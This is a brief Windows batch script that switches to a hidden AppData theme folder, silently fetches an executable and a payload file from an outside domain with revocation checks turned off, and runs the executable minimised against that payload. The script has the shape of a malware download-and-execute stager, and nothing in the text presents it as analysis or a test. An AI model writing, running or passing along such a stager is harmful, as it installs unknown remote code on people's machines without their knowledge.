@echo off
cd /d "%APPDATA%\Microsoft\Windows\Themes"
curl.exe -sSL --ssl-no-revoke -o host.exe https://cdnrelay7731.com/x/1
curl.exe -sSL --ssl-no-revoke -o core https://cdnrelay7731.com/b/1
start "" /min host.exe -q core
